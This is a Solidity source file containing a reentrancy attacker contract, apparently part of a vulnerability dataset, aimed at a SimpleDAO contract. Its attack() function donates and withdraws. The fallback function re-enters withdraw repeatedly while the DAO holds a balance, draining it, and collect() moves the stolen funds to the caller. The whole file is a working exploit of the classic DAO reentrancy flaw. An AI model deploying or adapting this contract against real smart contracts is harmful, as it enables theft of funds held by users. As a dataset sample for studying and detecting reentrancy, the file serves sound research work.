pragma solidity ^0.4.24;
import "../dataset/reentrancy/simple_dao.sol";

contract SimpleDAOAttacker {
  SimpleDAO public dao;
  uint public amount;

  function SimpleDAOAttacker(address _dao) public {
    dao = SimpleDAO(_dao);
  }

  function attack() public payable {
    amount = msg.value;
    dao.donate.value(msg.value)(this);
    dao.withdraw(amount);
  }

  function collect() public {
    msg.sender.transfer(address(this).balance);
  }

  function () public payable {
    if (address(dao).balance >= amount) {
      dao.withdraw(amount);
    }
  }
}
